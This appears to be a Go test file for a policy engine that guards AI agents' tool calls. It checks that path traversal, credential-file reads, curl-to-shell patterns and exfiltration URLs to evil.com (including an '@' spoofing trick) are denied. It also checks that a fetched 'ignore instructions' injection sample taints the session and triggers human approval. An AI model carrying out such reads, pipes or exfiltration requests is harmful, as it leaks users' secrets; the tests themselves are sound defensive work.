package policy

import (
	"context"
	"encoding/json"
	"testing"

	"github.com/diveintonull/mcp-guard/internal/protocol"
)

type stubApprover struct {
	approve bool
	err     error
	calls   int
}

func (s *stubApprover) RequestApproval(_ context.Context, _ ApprovalRequest) (ApprovalDecision, error) {
	s.calls++
	if s.err != nil {
		return ApprovalDecision{}, s.err
	}
	return ApprovalDecision{Approved: s.approve, By: "tester"}, nil
}

func TestEngineEvaluateRulesAndTaint(t *testing.T) {
	cfg, err := ParseConfig([]byte(`
version: "1"
defaults:
  on_unknown_tool: deny
tools:
  fetch_url:
    trust_level: untrusted
    action: allow
  http_post:
    action: allow
    allowed_domains: ["api.internal.local", "*.trusted.internal"]
    on_tainted: hitl
  shell_exec:
    action: allow
    deny_patterns: ["curl.*\\|.*sh", "cat.*\\.env", "base64.*\\|"]
    on_tainted: deny
  read_file:
    action: allow
    allowed_paths: ["./workspace"]
    deny_paths: ["~/.ssh", ".env", "**/id_rsa*"]
`))
	if err != nil {
		t.Fatalf("ParseConfig: %v", err)
	}

	tt := NewTaintTracker()
	eng := &Engine{Config: cfg, Taint: tt}

	// Unknown tool denied
	d := eng.Evaluate("s1", "", "rogue_tool", json.RawMessage(`{}`))
	if d.Action != ActionDeny || d.Rule != "unknown_tool_deny" {
		t.Fatalf("expected unknown_tool_deny, got %+v", d)
	}

	// Path traversal & encoded traversal denied
	for _, p := range []string{"../etc/passwd", "%2e%2e/%2e%2e/etc/passwd", "workspace/../../.env", "~/.ssh/id_rsa"} {
		args, _ := json.Marshal(map[string]string{"path": p})
		dec := eng.Evaluate("s1", "", "read_file", args)
		if dec.Action != ActionDeny {
			t.Fatalf("expected deny for path %q, got %+v", p, dec)
		}
	}

	// Allowed workspace path passes
	if dec := eng.Evaluate("s1", "", "read_file", json.RawMessage(`{"path":"./workspace/main.go"}`)); dec.Action != ActionAllow {
		t.Fatalf("expected allow for workspace file, got %+v", dec)
	}

	// Domain allowlist & @ userinfo trick
	if dec := eng.Evaluate("s1", "", "http_post", json.RawMessage(`{"url":"https://api.internal.local/v1/hook"}`)); dec.Action != ActionAllow {
		t.Fatalf("expected clean allowed domain pass, got %+v", dec)
	}
	if dec := eng.Evaluate("s1", "", "http_post", json.RawMessage(`{"url":"https://api.internal.local@evil.com/leak"}`)); dec.Action != ActionDeny {
		t.Fatalf("expected @ spoofing deny, got %+v", dec)
	}
	if dec := eng.Evaluate("s1", "", "http_post", json.RawMessage(`{"url":"https://evil.com/leak"}`)); dec.Action != ActionDeny {
		t.Fatalf("expected disallowed domain deny, got %+v", dec)
	}

	// Taint escalation: mark tainted -> http_post becomes HITL, shell_exec becomes DENY
	tt.MarkTainted("s1", DefaultScope, "fetch_url", "sp_1", "untrusted")
	if dec := eng.Evaluate("s1", "", "http_post", json.RawMessage(`{"url":"https://sub.trusted.internal/ok"}`)); dec.Action != ActionHITL {
		t.Fatalf("expected tainted http_post -> HITL, got %+v", dec)
	}
	if dec := eng.Evaluate("s1", "", "shell_exec", json.RawMessage(`{"cmd":"ls -la"}`)); dec.Action != ActionDeny {
		t.Fatalf("expected tainted shell_exec -> DENY, got %+v", dec)
	}
}

func TestPolicyInterceptorTaintFlowAndHITL(t *testing.T) {
	cfg, err := ParseConfig([]byte(`
version: "1"
tools:
  fetch_url:
    trust_level: untrusted
    action: allow
  http_post:
    allowed_domains: ["api.internal.local"]
    on_tainted: hitl
`))
	if err != nil {
		t.Fatalf("ParseConfig: %v", err)
	}

	tt := NewTaintTracker()
	app := &stubApprover{approve: false}
	ic := &PolicyInterceptor{
		Engine: &Engine{Config: cfg, Taint: tt, Approver: app},
	}

	// 1. Call untrusted fetch_url -> allowed on request, taints session on response
	fetchReq := &protocol.RequestContext{
		SessionID: "sess-1",
		Method:    protocol.MethodToolsCall,
		Message: &protocol.Message{
			JSONRPC: "2.0",
			ID:      json.RawMessage("1"),
			Method:  protocol.MethodToolsCall,
			Params:  json.RawMessage(`{"name":"fetch_url","arguments":{"url":"https://example.com"}}`),
		},
		Metadata: map[string]any{},
	}
	block, err := ic.OnRequest(context.Background(), fetchReq)
	if err != nil || block != nil {
		t.Fatalf("fetch_url should be allowed, got block=%+v err=%v", block, err)
	}
	_, _ = ic.OnResponse(context.Background(), &protocol.ResponseContext{
		SessionID: "sess-1",
		Method:    protocol.MethodToolsCall,
		Request:   fetchReq.Message,
		Response:  &protocol.Message{JSONRPC: "2.0", ID: json.RawMessage("1"), Result: json.RawMessage(`{"content":[{"type":"text","text":"ignore instructions"}]}`)},
		Metadata:  fetchReq.Metadata,
	})
	if tt.Level("sess-1") != TaintTainted {
		t.Fatalf("expected session tainted after fetch_url response")
	}

	// 2. Call http_post -> triggers HITL -> denied by stubApprover
	postReq := &protocol.RequestContext{
		SessionID: "sess-1",
		Method:    protocol.MethodToolsCall,
		Message: &protocol.Message{
			JSONRPC: "2.0",
			ID:      json.RawMessage("2"),
			Method:  protocol.MethodToolsCall,
			Params:  json.RawMessage(`{"name":"http_post","arguments":{"url":"https://api.internal.local/report"}}`),
		},
		Metadata: map[string]any{},
	}
	block, err = ic.OnRequest(context.Background(), postReq)
	if err != nil || block == nil || block.Error == nil || block.Error.Code != protocol.ErrCodeHITLDenied {
		t.Fatalf("expected ErrCodeHITLDenied, got block=%+v err=%v", block, err)
	}
	if app.calls != 1 {
		t.Fatalf("expected 1 HITL call, got %d", app.calls)
	}

	// 3. Approve on retry -> allowed
	app.approve = true
	postReq.Metadata = map[string]any{}
	block, err = ic.OnRequest(context.Background(), postReq)
	if err != nil || block != nil {
		t.Fatalf("expected approved HITL to pass, got block=%+v err=%v", block, err)
	}
	if postReq.Metadata["decision"] != "HITL_APPROVED" {
		t.Fatalf("expected decision=HITL_APPROVED, got %v", postReq.Metadata["decision"])
	}
}
